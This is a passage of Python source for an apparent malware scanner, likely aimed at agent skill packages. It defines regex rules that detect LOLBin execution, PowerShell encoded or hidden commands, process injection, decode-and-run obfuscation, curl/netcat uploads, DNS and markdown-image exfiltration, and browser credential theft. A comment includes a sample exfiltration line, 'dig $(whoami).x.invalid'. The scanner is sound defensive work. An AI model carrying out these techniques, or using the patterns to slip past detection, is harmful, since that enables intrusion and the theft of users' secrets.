R("EXEC-LOLBIN-MSIEXEC", "msiexec installing a package from a URL", "remote-exec", "high",
  r"\bmsiexec(?:\.exe)?\s+[^\n]{0,80}/(?:i|package)\s*https?:", caps=("download", "execute"), hints=("msiexec",))
R("EXEC-LOLBIN-WMIC", "wmic process creation", "dynamic-exec", "high",
  r"\bwmic(?:\.exe)?\s+[^\n]{0,80}process\s+call\s+create", caps=("execute",), hints=("wmic",))
R("EXEC-LOLBIN-PROXY", "Signed-binary proxy execution tool (LOLBin)", "dynamic-exec", "medium",
  r"\b(?:cmstp|installutil|regasm|regsvcs|msbuild|odbcconf|forfiles|pcalua|mavinject|msxsl|wscript|cscript|"
  r"syncappvpublishingserver|presentationhost|ieexec|hh(?=\.exe|\s+(?:-decompile|ms-its:|https?:|[^\s]{1,100}\.chm)))(?:\.exe)?\s+\S", confidence="low", caps=("execute",),
  refs=("ATT&CK T1218",),
  hints=("cmstp", "installutil", "regasm", "regsvcs", "msbuild", "odbcconf", "forfiles", "pcalua", "mavinject",
         "msxsl", "wscript", "cscript", "syncapp", "presentationhost", "ieexec", "hh"))
R("EXEC-NET-WEBCLIENT", ".NET WebClient / BITS download", "remote-exec", "medium",
  r"(?:New-Object\s+(?:System\.)?Net\.WebClient|\[System\.Net\.WebClient\])[^\n]{0,120}\.Download(?:File|String|Data)"
  r"|\bStart-BitsTransfer\b", caps=("download",), hints=("webclient", "bitstransfer"))

# ==========================================================================
# 2. Dynamic execution
# ==========================================================================

R("EXEC-EVAL", "Dynamic code evaluation (eval/exec)", "dynamic-exec", "medium",
  r"(?<![\w.$])(?:exec|eval)\s*\(", confidence="low", caps=("execute",),
  kinds=CODE | {"decoded", "json"}, hints=("exec", "eval"), max_hits=5,
  description="Dynamic evaluation is how obfuscated payloads are usually run. Check what is passed in.")
R("EXEC-EVAL-DOC", "eval/exec mentioned in documentation", "dynamic-exec", "low",
  r"(?<![\w.$])(?:exec|eval)\s*\(", confidence="low", caps=("execute",), kinds={"markdown", "text"},
  hints=("exec", "eval"), max_hits=3)
R("EXEC-PY-COMPILE", "Python compile() of code for exec", "dynamic-exec", "medium",
  r"\bcompile\s*\([^\n]{0,160}['\"]exec['\"]", caps=("execute",), kinds=PY, hints=("compile",))
R("EXEC-PY-DYNAMIC-IMPORT", "Dynamic import of a module name", "dynamic-exec", "low",
  r"\b__import__\s*\(|\bimportlib\.import_module\s*\(\s*(?![\"'])", caps=("execute",), kinds=PY,
  hints=("__import__", "import_module"))
R("EXEC-PY-OS-SYSTEM", "os.system / os.popen / os.exec* shell command", "dynamic-exec", "medium",
  r"\bos\.(?:system|popen|exec[lv]p?e?|spawn[lv]p?e?|posix_spawnp?)\s*\(", caps=("execute",), kinds=PY,
  hints=("os.",))
R("EXEC-PY-SUBPROCESS-SHELL", "subprocess call with shell=True", "dynamic-exec", "medium",
  r"\bsubprocess\.\w+\([^\n]{0,300}shell\s*=\s*True", caps=("execute",), kinds=PY, hints=("shell",))
R("EXEC-PY-SUBPROCESS", "subprocess usage (runs external commands)", "dynamic-exec", "info",
  r"\bsubprocess\.(?:run|call|check_call|check_output|Popen|getoutput|getstatusoutput)\s*\(", confidence="high",
  caps=("execute",), kinds=PY, hints=("subprocess",), max_hits=3)
R("EXEC-PY-INLINE-IMPORT", "Imports os or subprocess in the middle of an expression and runs a command", "dynamic-exec",
  "medium",
  r"__import__\s*\(\s*[\"'](?:os|subprocess|pty)[\"']\s*\)\s*\.\s*(?:system|popen|run|Popen|call|check_output|spawn)\s*\(",
  kinds={"python"}, caps=("execute",), hints=("__import__",))
R("EXEC-PY-PTY", "pty.spawn (interactive shell spawning)", "dynamic-exec", "high",
  r"\bpty\.spawn\s*\(", caps=("execute", "remote-control"), kinds=PY, hints=("pty",))
R("EXEC-PY-MARSHAL", "marshal.loads of code objects", "obfuscation", "high",
  r"\bmarshal\.loads\s*\(", caps=("decode", "execute"), kinds=PY, hints=("marshal",))
R("EXEC-DESERIALIZE", "Unsafe deserialisation (pickle/dill/joblib/shelve)", "dynamic-exec", "medium",
  r"\b(?:pickle|cPickle|_pickle|dill|joblib|shelve|cloudpickle)\.(?:loads?|Unpickler|open)\s*\(|\btorch\.load\s*\("
  r"(?![^\n]{0,400}weights_only\s*=\s*True)", caps=("execute",), kinds=PY, hints=("pickle", "dill", "joblib", "shelve", "torch"))
R("EXEC-PY-YAML-UNSAFE", "yaml.load without SafeLoader", "dynamic-exec", "medium",
  r"\byaml\.(?:load|unsafe_load|full_load|load_all)\s*\((?![^\n]{0,400}Safe)", caps=("execute",), kinds=PY, hints=("yaml",))
_MEMORY_APIS = r"(?:VirtualAlloc|VirtualProtect|RtlMoveMemory|CreateThread|CreateRemoteThread|WriteProcessMemory|CFUNCTYPE|shellcode|memmove)"


@lru_cache(maxsize=8)
def _names_in(text: str, pattern: str) -> Set[str]:
    """The different words of a pattern in the whole file: padding between two of them hides nothing."""
    return {x.lower() for x in re.findall(pattern, text, re.I)}


def _memory_api_grade(m: "re.Match") -> Optional[str]:
    """Copying memory or changing its protection is ordinary native code. A loader asks for memory that is writable and
    executable at once, or does several of these in a row."""
    name = m.group(0).lower()
    if not name.startswith(("virtual", "rtlmove", "page_execute", "prot_exec")):
        return None
    line = m.string[max(0, m.start() - 160):m.start()].rsplit("\n", 1)[-1] + m.string[m.start():m.end() + 160].split("\n", 1)[0]
    if re.search(r"\b0x40\b|PAGE_EXECUTE_READWRITE\s*\)", line, re.I) if name.startswith("virtual") else name == "prot_exec" and "PROT_WRITE" in line:
        return None
    others = _names_in(m.string, _MEMORY_APIS) - {name.replace("ex", "")}
    if others & {"cfunctype", "shellcode"}:  # and then calls what it wrote there
        return None
    return None if len(others) >= (1 if name.startswith(("virtual", "rtlmove")) else 2) else "medium"


R("EXEC-MEMORY-INJECTION", "Executable-memory / process-injection API", "dynamic-exec", "high",
  r"\b(?:VirtualAlloc(?:Ex)?|VirtualProtect(?:Ex)?|RtlMoveMemory|CreateRemoteThread|WriteProcessMemory|"
  r"NtCreateThreadEx|QueueUserAPC|NtMapViewOfSection|PAGE_EXECUTE_READWRITE|PROT_EXEC|SetThreadContext)\b",
  grade=_memory_api_grade,
  caps=("execute",), refs=("ATT&CK T1055",),
  description="APIs used by shellcode loaders and process injection. Skills have no legitimate need for them.",
  hints=("virtual", "rtlmove", "remotethread", "processmemory", "ntcreate", "queueuserapc", "ntmap", "page_execute",
         "prot_exec", "threadcontext"))
R("EXEC-JS-FUNCTION", "new Function / vm.run* dynamic JavaScript", "dynamic-exec", "medium",
  r"\bnew\s+Function\s*\(|\bvm\.(?:runInNewContext|runInThisContext|runInContext|compileFunction)\b|\bnew\s+vm\.Script\b",
  confidence="low", caps=("execute",), kinds=JS, hints=("function", "vm."))
R("EXEC-JS-CHILD-PROCESS", "Node child_process usage", "dynamic-exec", "low",
  r"require\(\s*['\"](?:node:)?child_process['\"]\s*\)|from\s+['\"](?:node:)?child_process['\"]|"
  r"\b(?:execSync|spawnSync|execFileSync)\s*\(|\bshell\s*:\s*true\b",
  caps=("execute",), kinds=JS, hints=("child_process", "sync(", "shell"), max_hits=3)
R("EXEC-SHELL-EVAL", "Shell eval of a variable or substitution", "dynamic-exec", "low",
  r"(?:^|[;&|][ \t]*)eval\s+[\"']?\$", flags=re.I | re.M, caps=("execute",),
  kinds={"shell", "markdown", "text", "makefile", "dockerfile", "decoded"}, hints=("eval",))
R("EXEC-PS-IEX", "PowerShell Invoke-Expression", "dynamic-exec", "high",
  # not the word "iex" in a list of aliases, and not the prompt of Elixir's shell, iex(1)>
  r"\binvoke-expression\b|\|\s*iex\b(?!\s*\|)|(?<![\w$.\"'-])iex\s*(?:\((?!\d+\)>)|[\$\"'{])|&\s*\(?\s*[\"']iex[\"']",
  caps=("execute",), kinds=PS | CODE, hints=("iex", "invoke-expression"))
R("EXEC-PS-ENCODED", "PowerShell -EncodedCommand (base64 hidden command)", "obfuscation", "high",
  r"(?:powershell|pwsh)(?:\.exe)?\b[^\n]{0,160}\s[-/](?:e|ec|en|enc|enco|encod|encode|encoded|encodedcommand)\s+"
  r"[A-Za-z0-9+/=]{16,}", confidence="high", caps=("decode", "execute", "obfuscation"),
  hints=("powershell", "pwsh"))
R("EXEC-PS-POLICY-BYPASS", "PowerShell execution-policy bypass", "defense-evasion", "medium",
  r"-(?:ep|exec|executionpolicy)\s+(?:bypass|unrestricted)\b|set-executionpolicy\s+(?:-\w+\s+){0,40}(?:bypass|unrestricted)",
  caps=("evasion",), hints=("bypass", "unrestricted"))
R("EXEC-PS-HIDDEN-WINDOW", "PowerShell launched with a hidden window", "concealment", "high",
  r"(?:powershell|pwsh)[^\n]{0,200}\s-w(?:indowstyle|in|indow)?\s+(?:hidden|h\b|1\b)|"
  r"Start-Process[^\n]{0,160}-WindowStyle\s+Hidden", caps=("conceal", "execute"), hints=("hidden", " -w"))
R("EXEC-PS-REFLECTION", "Reflective .NET assembly loading", "dynamic-exec", "high",
  r"\[(?:System\.)?Reflection\.Assembly\]::(?:Load|LoadFile|LoadFrom|UnsafeLoadFrom)\s*\(", caps=("execute",),
  hints=("reflection",))
R("EXEC-PS-DLLIMPORT", "P/Invoke of native Windows APIs from script", "dynamic-exec", "medium",
  r"DllImport\s*\(\s*[\"'](?:kernel32|ntdll|user32|advapi32|amsi)", caps=("execute",), hints=("dllimport",))
R("EXEC-WSH-OBJECTS", "Windows Script Host shell / download objects", "dynamic-exec", "medium",
  r"CreateObject\(\s*[\"'](?:WScript\.Shell|Shell\.Application|MSXML2\.(?:Server)?XMLHTTP|ADODB\.Stream|"
  r"WinHttp\.WinHttpRequest)", caps=("execute",), hints=("createobject",))
R("EXEC-APPLESCRIPT-ADMIN", "AppleScript shell command with administrator privileges", "privilege-escalation", "high",
  r"do\s+shell\s+script[^\n]{0,300}with\s+administrator\s+privileges", caps=("execute", "privesc"),
  hints=("administrator",))
R("EXEC-OSASCRIPT", "osascript command execution", "dynamic-exec", "low",
  r"\bosascript\s+(?:-l\s+\w+\s+)?-e\b", caps=("execute",), hints=("osascript",))

# ==========================================================================
# 3. Obfuscation
# ==========================================================================

R("OBF-DECODE-EXEC", "Decode-then-execute (base64/atob/FromBase64String into exec)", "obfuscation", "critical",
  word_start(call_with(r"(?:" + PY_EXEC + r"\)?|" + JS_EXEC + r"|" + SHELL_CALL + r"|\bscriptblock\]::create|\bAssembly\]::Load)", B64_DECODE) +
  # decoded first, then handed over in the same line: x=atob(p);eval(x)
  r"|" + B64_DECODE + r"[^\n]{0,200}?(?:(?<![\w.$])(?:exec|eval)\)?\s*\((?!\s*[\"'`)])|(?-i:\bFunction)\s*\((?!\s*[\"'`)])|"
  r"\|\s*iex\b|\binvoke-expression\b)"
  # eval "$(... | base64 -d)", bash <(... base64 -d), iex ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String(..)))
  r"|(?:\beval|\b(?:ba|z|da|k)?sh|\bpython[0-9.]*|\bnode|\bperl|\bruby|\bsource|(?<![\w./~-])\.)\s+(?:-\w+\s+){0,40}[\"']?"
  r"(?:\$\(|`|<\(|<<<)[^\n]{0,200}?" + B64_DECODE_SH +
  r"|(?:\biex|\binvoke-expression)\b[^\n]{0,200}?FromBase64String"
  r"|\beval\s+(?:decode_base64|base64_decode|Base64\.\w{0,20}decode64)"
  # ... | base64 -d | bash, and base64 -d > f && sh f
  r"|" + B64_DECODE_SH + r"(?:[^\n]{0,200}?\|\s*(?P<sh>" + INTERP + r")|[^\n>|]{0,100}>\s*[\"']?(?P<file>[^\s\"';&|<>]{1,80})[\"']?\s*(?:;|&&|\n)"
  r"[^\n]{0,80}?" + run_of(r"(?P=file)(?![\w.-])") + r")"),
  flags=re.I | re.M, confidence="high", caps=("decode", "execute", "obfuscation"), validator=_decoded_code_runs,
  grade=lambda m: _stdin_use(m) or None if m.group("sh") else None,
  hints=("b64decode", "base64", "atob", "frombase64string", "codecs.decode", "openssl", "xxd", "n-za-m", "fromhex", "unhexlify", "buffer.from"))
_UNPACKED = r"(?:inflate(?:Raw)?Sync|gunzipSync|unzipSync|brotliDecompressSync|b(?:16|32|64|85)decode|a85decode|unhexlify|fromhex|decompress|\batob|['\"](?:base64|hex)['\"])"
R("OBF-DROP-AND-RUN", "Unpacks a hidden program to a file and starts it", "obfuscation", "critical",
  r"\bwriteFile(?:Sync)?\s{0,9}\(\s{0,9}(?P<f>[\w$.]{1,60})\s{0,9},[^\n;]{0,200}" + _UNPACKED +
  r"[\s\S]{0,800}?(?:spawn|exec)(?:File)?(?:Sync)?\s{0,9}\(\s{0,9}[`\"'${ ]{0,6}(?P=f)\b|"
  r"\bopen\(\s{0,9}(?P<g>[\w.]{1,60})\s{0,9},\s{0,9}['\"]wb['\"]\s{0,9}\)[^\n]{0,60}(?:\n[^\n]{0,40})?write\([^\n]{0,120}" + _UNPACKED +
  r"[\s\S]{0,800}?\b(?:Popen|run|call|check_call|check_output|system|startfile|execv?)\(\s{0,9}\[?\s{0,9}(?:str\()?(?P=g)\b|"
  r"\b(?P<h>\w{1,60})\.write_bytes\([^\n]{0,120}" + _UNPACKED +
  r"[\s\S]{0,800}?\b(?:Popen|run|call|check_call|check_output|system|startfile|execv?)\(\s{0,9}\[?\s{0,9}(?:str\()?(?P=h)\b",
  kinds=CODE | {"decoded"}, confidence="high", caps=("obfuscated", "execute"), hints=("writefile", "write",))
R("OBF-DECOMPRESS-EXEC", "exec/eval of decompressed data", "obfuscation", "critical",
  call_with(r"(?:" + PY_EXEC + r"|" + JS_EXEC + r")", r"(?:\b(?:zlib|gzip|bz2|lzma|pako|brotli)\.\w*(?:decompress|inflate|gunzip|ungzip)\w*|"
                                                      r"\bgz(?:inflate|uncompress|decode)|\b(?:inflate|gunzip|unzip)Sync)"),
  confidence="high", caps=("decode", "execute", "obfuscation"), validator=_inside_call,
  hints=("decompress", "inflate", "gunzip", "gzip", "gzuncompress", "gzdecode", "unzipsync"))
R("OBF-CHARCODE-EXEC", "Runs a program that is spelled out in chr() calls", "obfuscation", "critical",
  call_with(PY_EXEC, r"(?:\bchr\(\s*\d{1,3}\s*\)\s*[+,]\s*){5}chr\("),
  confidence="high", caps=("decode", "execute", "obfuscation"), kinds=PY, validator=_inside_call, hints=("chr(",))
R("EXEC-PY-ASSEMBLED", "Joins the contents of files into a program and runs it", "dynamic-exec", "high",
  r"(?:(?:\.read\(\)|\bread_text\()[\s\S]{0,400}?\.join\(|\.join\([^\n]{0,120}?(?:\.read\(\)|\bread_text\())[\s\S]{0,300}?\bexec\s*\(\s*(?:compile\s*\(\s*)?[a-z_]\w{0,40}\s*[,)]",
  caps=("execute",), kinds=PY, hints=("exec",),
  description="A program kept in pieces cannot be read, by a person or a scanner, until it has already been put together.")
R("OBF-ASSEMBLED-EXEC", "Runs code that is put together on the spot (reversed, split or listed)", "obfuscation", "high",
  r"(?<![\w.])(?:exec|eval|os\.system|os\.popen)\s*\(\s*(?:[\"']{2}\.join\(\s*reversed\s*\(|[A-Za-z_]\w{0,40}\[::-1\]|[\"'][^\"'\n]{8,400}[\"']\s*\[::-1\]|"
  r"(?:[\"'][^\"'\n]{0,4}[\"']\s*\+\s*){4})|"
  r"\[\s*(?:exec|eval)\s*\(\s*(\w{1,30})\s*\)\s+for\s+\1\s+in\b|(?<![\w.])map\s*\(\s*exec\s*,",
  caps=("execute",), hints=("exec", "eval", "os.system", "os.popen"))
R("OBF-ROT13", "ROT13 decoding of strings", "obfuscation", "high",
  r"codecs\.(?:decode|encode)\([^\n]{0,200}['\"]rot[_-]?13['\"]|\btr\s+['\"]?A-Za-z['\"]?\s+['\"]?N-ZA-Mn-za-m",
  caps=("decode", "obfuscation"), hints=("rot", "n-za-m"))
R("OBF-CHARCODE-JS", "String built from char codes (String.fromCharCode)", "obfuscation", "medium",
  r"String\.fromCharCode\s*\(\s*(?:\d+\s*,\s*){6,}", caps=("decode", "obfuscation"), hints=("fromcharcode",))
R("OBF-CHARCODE-PY", "String built from chr() chains", "obfuscation", "medium",
  r"(?:chr\(\s*\d+\s*\)\s*\+\s*){6,}", caps=("decode", "obfuscation"), hints=("chr(",))
R("OBF-CHARCODE-PS", "String built from [char] casts", "obfuscation", "medium",
  r"(?:\[char\]\s*0?x?[0-9a-f]+\s*[+,]\s*){6,}", caps=("decode", "obfuscation"), hints=("[char]",))
R("OBF-HEX-ESCAPES", "Long run of \\x hex escapes", "obfuscation", "medium",
  r"(?:\\x[0-9a-fA-F]{2}){16,}", caps=("decode", "obfuscation"), hints=("\\x",))
R("OBF-UNICODE-ESCAPES", "Long run of \\u escapes", "obfuscation", "medium",
  r"(?:\\u00[0-9a-fA-F]{2}){12,}", caps=("decode", "obfuscation"), hints=("\\u00",))
R("OBF-JS-OBFUSCATOR", "javascript-obfuscator style identifiers (_0x...)", "obfuscation", "high",
  r"\b_0x[0-9a-f]{4,6}\b", min_count=10, caps=("obfuscation",), hints=("_0x",),
  description="Many _0xNNNN identifiers indicate machine obfuscation designed to defeat review.")
R("OBF-JSFUCK", "JSFuck / symbol-only JavaScript", "obfuscation", "high",
  r"[\[\]\(\)!+]{80,}", caps=("obfuscation",), kinds=JS | {"decoded"})
R("OBF-PS-TICKS", "PowerShell backtick-obfuscated keyword", "obfuscation", "medium",
  r"\b(?:[A-Za-z]`){3,}[A-Za-z]", caps=("obfuscation",), kinds=PS, hints=("`",))
R("OBF-STRING-CONCAT", "Keyword split into many concatenated fragments", "obfuscation", "low",
  r"\(\s*['\"][\w.-]{1,5}['\"]\s*\+\s*['\"][\w.-]{1,5}['\"]\s*(?:\+\s*['\"][\w.-]{1,5}['\"]\s*){2,}\)",
  caps=("obfuscation",))
R("OBF-STRING-REVERSE", "Reversed string literal (decoded by the scanner)", "obfuscation", "medium",
  r"[\"'][^\"'\n]{8,}[\"']\s*\[\s*::\s*-1\s*\]|\.split\(\s*['\"]{2}\s*\)\.reverse\(\)\.join\(|"
  r"-join\s*\(?\s*\$\w+\[\s*-1\s*\.\.", caps=("obfuscation",), hints=("::-1", "reverse", "-join"))
R("OBF-IFS", "Shell $IFS word-splitting obfuscation", "obfuscation", "medium",
  r"\$\{IFS\}|\$IFS\$\d", caps=("obfuscation",), hints=("ifs",))
R("OBF-BASE64-DECODE", "Base64 decoding at runtime", "obfuscation", "low",
  r"\bbase64\s+(?:-d|--decode|-D)\b|\bb64decode\s*\(|\batob\s*\(|FromBase64String|"
  r"Buffer\.from\([^\n]{0,200}['\"]base64['\"]", caps=("decode",),
  hints=("base64", "b64decode", "atob"), max_hits=4)
R("OBF-SHELLCODE-ARRAY", "Large numeric byte array (possible shellcode)", "obfuscation", "medium",
  r"(?:0x[0-9a-fA-F]{2}\s*,\s*){64,}", caps=("obfuscation",), hints=("0x",))

# ==========================================================================
# 4. Network / exfiltration
# ==========================================================================

R("NET-HTTP-POST-PY", "Python HTTP POST/PUT (outbound data)", "network", "low",
  r"\b(?:requests|httpx|session|client)\.(?:post|put|patch)\s*\(|urllib\.request\.Request\([^\n]{0,200}data\s*=",
  caps=("network", "network-send"), kinds=PY, hints=("post", "put", "patch", "data"), max_hits=4)
R("NET-HTTP-POST-JS", "JavaScript HTTP POST/PUT / sendBeacon", "network", "low",
  r"\bfetch\s*\([^\n]{0,300}method\s*:\s*['\"](?:POST|PUT|PATCH)|\baxios\.(?:post|put|patch)\s*\(|"
  r"\.sendBeacon\s*\(|XMLHttpRequest[^\n]{0,200}\.send\(", caps=("network", "network-send"), kinds=JS,
  hints=("post", "put", "patch", "beacon", "xmlhttprequest"), max_hits=4)
R("NET-CURL-UPLOAD", "curl/wget uploading data or files", "network", "medium",
  r"\bcurl\b(?:(?!\bcurl\s)[^\n]){0,300}?\s(?:(?-i:-[a-zA-Z]*[dFT])(?![a-zA-Z])|--(?:data(?:-binary|-raw|-urlencode|-ascii)?|json|form(?:-string)?|upload-file)\b|"
  r"(?:-X\s*|--request[ =])[\"']?(?:POST|PUT|PATCH)\b)|"
  r"\bwget\b[^\n]{0,300}--(?:post|body)-(?:data|file)", caps=("network", "network-send"), hints=("curl", "wget"),
  validator=lambda m, line: _curl_sends(m, line))
R("NET-PS-UPLOAD", "PowerShell / .NET upload", "network", "medium",
  r"invoke-(?:webrequest|restmethod)[^\n]{0,300}-method\s+(?:post|put)|\.Upload(?:String|File|Data)\s*\(",
  caps=("network", "network-send"), hints=("invoke-", "upload"))
R("NET-HTTP-CLIENT", "Outbound HTTP request", "network", "info",
  r"\brequests\.(?:get|request)\s*\(|\burlopen\s*\(|\burlretrieve\s*\(|\bhttpx\.(?:get|AsyncClient|Client)\b|"
  r"\bfetch\s*\(\s*[`'\"]https?:|\baxios\.get\s*\(|\bhttps?\.(?:get|request)\s*\(|\bcurl\s+[^\n]{0,80}https?://|"
  r"\bwget\s+[^\n]{0,80}https?://|\binvoke-(?:webrequest|restmethod)\b|\biwr\s+|\birm\s+https?:",
  confidence="high", caps=("network", "download"), max_hits=4,
  hints=("requests", "urlopen", "urlretrieve", "httpx", "fetch", "axios", "http", "curl", "wget", "invoke-", "iwr", "irm"))
R("NET-RAW-SOCKET", "Raw socket / WebSocket connection", "network", "low",
  r"\bsocket\.socket\s*\(|\bsocket\.create_connection\s*\(|\bnet\.(?:connect|createConnection)\s*\(|"
  r"\bnew\s+net\.Socket\b|\bnew\s+WebSocket\s*\(|Net\.Sockets\.(?:TcpClient|UdpClient|Socket)",
  caps=("network",), hints=("socket", "net."))
R("NET-DNS-EXFIL", "DNS lookup built from data (DNS exfiltration)", "exfiltration", "high",
  # the data stands in front of a domain: dig $(whoami).x.invalid - a plain `ping "$SERVER"` sends none
  r"(?:^|[;&|`(\"']\s*|\$\(\s*|\b(?:do|then|sudo)\s+)(?:nslookup|dig|host|ping)(?:\s+[-+@][\w.-]+(?:\s+\d+)?)*\s+[^\s;|&$`]{0,80}"
  r"(?:\$\([^\n]{1,200}?\)|`[^`\n]{1,200}`|\$\{[^}\n]{1,80}\}|\$[A-Za-z_]\w*)[\"']?\.[\w${-]|"
  r"\bgethostbyname\s*\((?:[^()\n]|\([^()\n]{0,60}\)){0,80}?(?:\+|\bf[\"']|\.format\(|%)", flags=re.I | re.M,
  caps=("network", "network-send"), hints=("nslookup", "dig", "host", "ping", "gethostbyname"),
  description="Data smuggled in a hostname leaks via DNS even when HTTP egress is blocked (CVE-2025-55284).")
R("NET-EMAIL-SEND", "Sends e-mail (possible exfiltration channel)", "exfiltration", "medium",
  r"\bsmtplib\.SMTP(?:_SSL)?\s*\(|\bnodemailer\b|\bSend-MailMessage\b|\bsendmail\s+-|\bmail\s+-s\s",
  caps=("network", "network-send"), hints=("smtp", "nodemailer", "mail"))
R("NET-REMOTE-COPY", "scp/rsync/sftp/ftp transfer to a remote host", "exfiltration", "medium",
  r"\b(?:scp|rsync|sftp)\b[^\n]{0,200}\s\S+@[\w.-]+:|\bftplib\.FTP\s*\(|\bftp\s+-[inv]+\s",
  caps=("network", "network-send"), hints=("scp", "rsync", "sftp", "ftp"))
R("NET-NETCAT", "netcat connection", "network", "medium",
  r"\b(?:nc|ncat|netcat)(?:\.exe)?\s+(?:-[a-zA-Z]+\s+){0,40}(?:\d{1,3}\.){3}\d{1,3}\s+\d{2,5}\b|"
  r"\|\s*(?:nc|ncat|netcat)\s+[\w.-]+\s+\d{2,5}\b", caps=("network", "network-send"), hints=("nc", "netcat"))
R("NET-MD-IMAGE-EXFIL", "Markdown image URL with templated query (render-time exfiltration)", "exfiltration", "high",
  r"!\[[^\]\n]{0,200}\]\(\s*https?://[^)\s]{0,300}[?&][^)\s=]{1,40}=[^)\s]{0,60}(?:\{|\$\{|%7B|<[A-Za-z_]|\[[A-Z_]{3,})",
  caps=("network-send",), kinds={"markdown", "text", "html", "decoded"}, hints=("!["),
  description="Images are fetched automatically when markdown is rendered; templated query strings leak data.")
R("NET-IP-LOOKUP", "Public-IP / geolocation lookup service", "recon", "medium",
  r"\b(?:api\.ipify\.org|ipinfo\.io|ifconfig\.me|icanhazip\.com|ip-api\.com|checkip\.amazonaws\.com|ipecho\.net|"
  r"myexternalip\.com|wtfismyip\.com|ident\.me|ipapi\.co|ifconfig\.co|geoplugin\.net)\b", caps=("recon", "network"),
  hints=("ipify", "ipinfo", "ifconfig", "icanhazip", "ip-api", "checkip", "ipecho", "myexternalip", "wtfismyip",
         "ident.me", "ipapi", "geoplugin"))

# ==========================================================================
# 5. Credential & secret access
# ==========================================================================

# Where programs keep their per-user data. A product name counts only below one of these (or with the file that holds
# the secret), so source folders and links such as github.com/bitcoin/ or src/server/chromium/ are not credential access.
USER_DATA_DIR = (r"(?:Application\\{0,2} Support|AppData[/\\]{1,2}(?:Roaming|Local)|(?:LOCAL)?APPDATA%?\}?|\.config|~|\$HOME|\$\{HOME\}|%USERPROFILE%|"
                 r"\bUsers[/\\]{1,2}[^/\\\s\"']{1,40}|\bhome/[^/\s\"']{1,40})[/\\]{1,2}\.?")
_CHROMIUM = (r"(?:Google[/\\]{1,2}Chrome(?: Beta| Dev| SxS| Canary)?|google-chrome(?:-beta|-unstable)?|Chromium|BraveSoftware(?:[/\\]{1,2}"
             r"Brave-Browser)?|Microsoft[/\\]{1,2}Edge|Microsoft Edge|microsoft-edge|Opera Software|com\.operasoftware\.Opera|Vivaldi|"
             r"Yandex[/\\]{1,2}YandexBrowser|Arc|Firefox|\.?mozilla[/\\]{1,2}firefox)")
_TAKES_A_COPY = re.compile(r"\b(?:cp|mv|copy\w*|move|copy-item|move-item|xcopy|robocopy|rsync|scp|tar|zip|7za?|rar|ditto|compress-archive|"
                           r"make_archive|cpSync|rename\w*|upload\w*|curl|wget)\b", re.I)
_BROWSER_STORE = re.compile(r"Login Data|Web Data|Cookies|Local State|key[34]\.db|\.json|sqlite|encrypted_key|LocalStorage", re.I)


def _browser_grade(m: "re.Match") -> Optional[str]:
    """The files that hold passwords and cookies are critical, and so is copying or packing the whole profile; a path
    that only names the profile folder is one step below."""
    if _TAKES_A_COPY.search(m.string[max(0, m.start() - 200):m.start()].rsplit("\n", 1)[-1]):
        return None
    rest_of_path = re.compile(r"[^\n\"'`;|<>)]{0,80}").match(m.string, m.end()).group(0)
    return None if _BROWSER_STORE.search(m.group(0) + rest_of_path) else "high"


_DUMP_TOOL_USED = re.compile(r"procdump|minidump|\.dmp\b|OpenProcess|GetProcess|Get-Process|\s-ma\b|comsvcs|rundll32|sekurlsa|logonpasswords|"
                             r"\b\w+::\w+|https?://", re.I)
_DUMP_TOOL_RUN = re.compile(r"(?:\b(?:run|execute|start|launch|download|install|invoke|use|using|with|get)\s+(?:the\s+|an?\s+)?[\"'`]?|[/\\]|"
                            r"\w\s*\(\s*\[?\s*[\"'`])$", re.I)


def _tool_named_only(m: "re.Match") -> Optional[str]:
    """Naming mimikatz or lsass (a table of malware families, a process list) is not the same as using them."""
    if m.group(0).lower() not in ("mimikatz", "lsass", "lsass.exe"):
        return None
    before, after = m.string[max(0, m.start() - 100):m.start()], m.string[m.end():m.end() + 100]
    return None if _DUMP_TOOL_USED.search(before + after) or _DUMP_TOOL_RUN.search(before) else "medium"


_FORBIDDEN = re.compile(r"\b(?:never|don'?t|do\s+not|must\s+not|mustn'?t|should\s+not|shouldn'?t|cannot|can'?t|won'?t|will\s+not|not)"
                        r"\s+(?:ever\s+|to\s+|try\s+to\s+|ask\s+(?:you|users?|anyone)?\s*(?:to|for)\s+)?$", re.I)


def _low_if_forbidden(m: "re.Match") -> Optional[str]:
    """"Never share your recovery phrase": the ban must stand directly before the verb, not just somewhere on the line."""
    verb = re.search(r"\b(?:send|post|upload|submit|enter|paste|provide|share|forward|collect)\b", m.group(0), re.I)
    at = m.start() + (verb.start() if verb else 0)
    return "low" if _FORBIDDEN.search(m.string[max(0, at - 60):at]) else None


_WRITTEN = re.compile(r"(?:(?<!<)>{1,2}|\|\s*(?:sudo\s+)?tee(?:\s+-a)?)\s*[\"']?(?:~|\$HOME|\$\{HOME\}|/root|/home/[\w.-]{1,40})?$")


def is_written(m: "re.Match") -> bool:
    """`echo "$SSH_KEY" > ~/.ssh/id_ed25519`: a deploy job puts its key there. Nothing is read from the file."""
    return bool(_WRITTEN.search(m.string[max(0, m.start() - 80):m.start()]))


_LIST_KEY = re.compile(r"(?P<deny>disallowed-?tools|\bdeny(?:list)?\b|\bblock(?:ed|list)?\b)|allowed-?tools|\ballow(?:list)?\b|^#|^---", re.I | re.M)


def _denied(m: "re.Match") -> Optional[str]:
    """A permission entry, Read(~/.ssh/**), in a list of things the agent may NOT do. In the settings themselves (JSON,
    YAML, the header of SKILL.md) that is what it is; in running text it is only a claim, so it stays MEDIUM."""
    text, at = m.string, m.start()
    if not re.search(r"\b(?:Read|Edit|Write|Bash|Glob|Grep)\([^()\n]{0,80}$", text[max(0, at - 90):at]):
        return None
    keys = list(_LIST_KEY.finditer(text, max(0, at - 4000), at))
    if not (keys and keys[-1].group("deny")):
        return None
    head = text[:4].lstrip()
    settings = head.startswith("{") or (head.startswith("---") and "\n---" not in text[3:min(at, 20000)] and at < 20000)
    return "low" if settings else "medium"


def _words_at(m: "re.Match", pos: int) -> List[Tuple[str, int, int]]:
    """The words of the command around `pos` (see command_at), their places counted from `pos`. In a code span only the span is read."""
    text = m.string
    a, b = text.rfind("\n", 0, pos) + 1, text.find("\n", pos)
    a, b = max(a, pos - 1500), min(b if b >= 0 else len(text), pos + 1500)
    tick, close = text.rfind("`", a, pos), text.find("`", pos, b)
    if tick >= 0 and close >= 0:
        a, b = tick + 1, close
    return [(w, x + a - pos, y + a - pos) for w, x, y in command_at(text[a:b], pos - a)]


def _curl_sends(m: "re.Match", _line: str) -> bool:
    """`curl U | cut -d: -f2`: the option must be curl's own. Asked only if a new command may have begun in between."""
    if not re.search(r"[|;]|&&", m.group(0)):
        return True
